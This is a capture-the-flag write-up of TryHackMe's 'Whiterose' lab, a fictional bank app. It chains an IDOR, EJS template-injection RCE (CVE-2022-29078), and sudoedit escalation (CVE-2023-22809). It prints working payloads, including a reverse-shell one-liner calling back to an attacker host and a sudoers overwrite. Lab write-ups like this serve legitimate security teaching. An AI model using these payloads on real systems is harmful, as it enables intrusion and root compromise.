# TryHackMe — Whiterose Writeup

**Room:** Whiterose
**Platform:** TryHackMe
**Category:** Web Exploitation, IDOR, Server-Side Template Injection (SSTI/RCE), Linux Privilege Escalation

> ⚠️ Flags are redacted throughout this writeup in line with TryHackMe's policy on public writeups for active rooms. This document focuses on methodology and reasoning rather than final answers.

---

## Overview

Whiterose is a web-focused room centered around a fictional banking application, "Cyprus National Bank." The box requires chaining multiple vulnerabilities — virtual host enumeration, an Insecure Direct Object Reference (IDOR) in an internal chat feature, a known CVE in the EJS templating engine leading to remote code execution, and a sudo misconfiguration CVE for privilege escalation to root.

**Skills practiced:**
- Virtual host (vhost) enumeration
- Broken access control / IDOR exploitation
- Server-side template injection (SSTI) via a public CVE
- Reverse shell handling
- Linux privilege escalation via `sudoedit` environment variable abuse

---

## Reconnaissance

### Port Scanning

```
nmap -sV -sC <target-ip> -T4
```

(screenshots/Screenshot%202026-12-02%20113403.png)

Results:
- **22/tcp** — OpenSSH 7.6p1 (Ubuntu)
- **80/tcp** — nginx 1.14.0 (Ubuntu)

Only two open ports, so the web service on port 80 was the logical starting point.

### Initial Web Enumeration

A direct request to the IP on port 80 returned a minimal response. Visiting it in a browser required mapping a hostname first.

```
curl -I http://<target-ip>
```

<img src="images/02-curl-headers.png" width="700">

Browsing to the IP directly in Firefox triggered a failed lookup for a hostname the app expected — `cyprusbank.thm`. This was added to `/etc/hosts`:

```
echo "<target-ip> cyprusbank.thm" | sudo tee -a /etc/hosts
```

<img src="images/03-hostname-not-found.png" width="700">

The root site displayed a static "under maintenance" placeholder — a strong signal that the real application lived on a subdomain rather than the root vhost.

<img src="images/04-maintenance-page.png" width="700">

---

## Virtual Host Discovery

Directory brute-forcing on the root vhost returned nothing of interest (only the static placeholder page), confirming the real app was elsewhere. Pivoted to vhost enumeration:

```
gobuster vhost -u http://cyprusbank.thm -w /usr/share/wordlists/dirb/common.txt --append-domain -t 50 --exclude-length <baseline-size>
```

<img src="images/05-vhost-discovery.png" width="700">

This revealed a genuine vhost:

```
admin.cyprusbank.thm   Status: 302   → /login
```

Added to `/etc/hosts` and visited in the browser, landing on an admin/manager login page.

<img src="images/06-login-page.png" width="700">

---

## Initial Access

Authenticated to the admin panel using credentials provided as part of the room.

<img src="images/07-successful-login.png" width="700">

The panel exposed several sections: **Home, Search, Settings, Messages**.

### Account Search

The Search page listed customer names, balances, and partially masked phone numbers.

<img src="images/08-account-search.png" width="700">

### Settings — Access Restricted

As the initial low-privileged account, the Settings page returned a permissions error:

<img src="images/09-settings-restricted.png" width="700">

---

## Broken Access Control — IDOR in Internal Messages

The **Messages** feature loaded conversations via a predictable, unauthenticated-by-object parameter:

```
http://admin.cyprusbank.thm/messages/?c=<id>
```

There was no server-side check confirming the logged-in user was actually a participant in the requested conversation. Iterating through `c=` values exposed internal staff chat logs belonging to other accounts.

<img src="images/10-idor-messages.png" width="700">

One leaked conversation contained a staff member sharing their account password in plaintext during what appeared to be an internal "testing" request — a serious secondary finding (credentials should never be shared in cleartext over chat, and no audit/warning prevented it).

**Vulnerability class:** IDOR (CWE-639) — missing object-level authorization check.

**Impact:** Any authenticated low-privileged user could read any other user's private conversations by changing a single numeric parameter.

---

## Privilege Escalation (Web App Level) — Credential Reuse

Using the leaked credentials, logged in as a more privileged staff account. This unlocked the previously restricted **Settings** page.

<img src="images/11-settings-unlocked.png" width="700">

The Settings page allowed resetting a "customer" password by submitting a name and new password via a POST request to `/settings`.

---

## Remote Code Execution — CVE-2022-29078 (EJS Template Injection)

### Discovery

Submitting malformed input to `/settings` (missing the password field) triggered an unhandled server error, leaking a full Node.js stack trace:

<img src="images/12-stack-trace-leak.png" width="700">

This confirmed the backend stack:
- **Node.js / Express**
- **EJS** templating engine
- Application root at `/home/web/app/`

### Exploitation

The `/settings` endpoint passed user-controlled `settings[view options]` parameters directly into EJS's rendering configuration. This allowed overriding EJS's internal `outputFunctionName` option — a known vulnerability tracked as **CVE-2022-29078**, which permits arbitrary JavaScript execution server-side via Node's `process.mainModule.require(...)`.

**Proof of concept** (sanitized — IP replaced with placeholder):

```
name=d&password=f&settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('curl <YOUR_IP>:8000');s
```

Verified via an HTTP listener receiving inbound callbacks from the target:

<img src="images/13-ssti-poc-request.png" width="700">
<img src="images/14-ssti-poc-callback.png" width="700">

**Vulnerability class:** Server-Side Template Injection → Remote Code Execution (CVE-2022-29078).

**Reference:** [CVE-2022-29078 — GitHub Advisory](https://github.com/advisories/GHSA-phwq-j96m-2c2q)

### Reverse Shell

Replaced the callback payload with a reverse shell one-liner, executed via the same injection point:

```
settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('busybox nc <YOUR_IP> 4444 -e bash');s
```

Caught the connection with a local listener:

```
nc -lvnp 4444
```

<img src="images/15-reverse-shell-landed.png" width="700">

---

## User Flag

Obtained a shell as the `web` user. The user flag was located and read from the home directory structure (path generalized/redacted).

<img src="images/16-user-flag.png" width="700">

---

## Privilege Escalation — CVE-2023-22809 (sudoedit)

Basic post-exploitation enumeration:

```
sudo -l
```

<img src="images/17-sudo-l.png" width="700">

Output showed:

```
(root) NOPASSWD: sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

This specific, narrowly-scoped `sudoedit` permission is exploitable via **CVE-2023-22809**, a vulnerability in how `sudoedit` parses the `EDITOR` / `SUDO_EDITOR` environment variable. By injecting additional file arguments into that variable, it's possible to make `sudoedit` open and save changes to arbitrary files with root privileges — not just the file explicitly permitted by the sudoers rule.

### Exploitation

```bash
export EDITOR="vi -- /etc/sudoers"
sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

This resulted in root-privileged write access to `/etc/sudoers`, used to grant the current user full sudo rights:

```
web ALL=(ALL) NOPASSWD: ALL
```

Followed by:

```bash
sudo su
```

<img src="images/18-privesc-sudoedit.png" width="700">

**Vulnerability class:** Local Privilege Escalation via sudo environment variable injection (CVE-2023-22809).

**Reference:** [CVE-2023-22809 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-22809)

---

## Root Flag

Obtained a root shell via the method above. Root flag read and confirmed (redacted).

<img src="images/19-root-flag.png" width="700">

---

## Full Attack Chain Summary

1. Port scan → identified web service and SSH
2. Discovered required hostname (`cyprusbank.thm`) for proper vhost routing
3. vhost enumeration → found `admin.cyprusbank.thm`
4. Authenticated with provided low-privilege credentials
5. **IDOR** on `/messages/?c=<id>` → leaked a staff password via unauthorized access to internal chat
6. Reused leaked credentials to log in as a higher-privileged staff account
7. **CVE-2022-29078** (EJS SSTI) on `/settings` → remote code execution
8. Obtained reverse shell as `web` → read user flag
9. `sudo -l` revealed a narrow `sudoedit` permission
10. **CVE-2023-22809** (sudoedit EDITOR injection) → arbitrary root file write → full sudo access → root shell
11. Read root flag

---

## Remediation Recommendations

- **Fix IDOR:** Enforce server-side authorization checks verifying the requesting user is a genuine participant of a conversation before returning message data.
- **Never transmit credentials in plaintext** over internal chat/messaging features, regardless of internal trust assumptions.
- **Patch EJS** to a version unaffected by CVE-2022-29078, and never pass unsanitized user input into template rendering options.
- **Disable verbose error pages / stack traces** in production (`NODE_ENV=production`, custom error handlers) to avoid leaking source paths and internal logic.
- **Patch sudo** to a version unaffected by CVE-2023-22809, or avoid granting `sudoedit` rights on files that could be chained with environment variable abuse; validate `EDITOR`/`SUDO_EDITOR` or use `visudo`-style wrappers safely.

---

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory and vhost enumeration
- `Burp Suite` (Community Edition) — intercepting proxy, request tampering, Repeater
- `curl` — manual HTTP testing
- `netcat` — reverse shell listener
- Python's `http.server` — out-of-band callback verification
- Bash / standard Linux post-exploitation commands

---

## Disclaimer

This writeup documents a legally authorized penetration testing exercise against a TryHackMe lab environment. Techniques described here should only be applied to systems you own or are explicitly authorized to test.
